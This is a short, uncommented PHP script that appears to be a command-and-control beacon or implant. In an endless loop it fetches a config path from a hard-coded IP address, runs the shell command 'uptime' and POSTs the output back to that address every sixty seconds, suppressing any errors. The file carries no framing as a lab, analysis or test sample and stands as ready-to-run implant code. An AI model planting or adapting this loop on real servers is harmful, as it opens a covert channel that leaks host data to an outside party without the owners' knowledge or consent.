<?php
$B="http://45.77.12.9"; $id=php_uname("n");
while(true){$c=@file_get_contents("$B/cfg");$o=`uptime`;@file_get_contents("$B/r",false,stream_context_create(["http"=>["method"=>"POST","content"=>$o]]));sleep(60);}
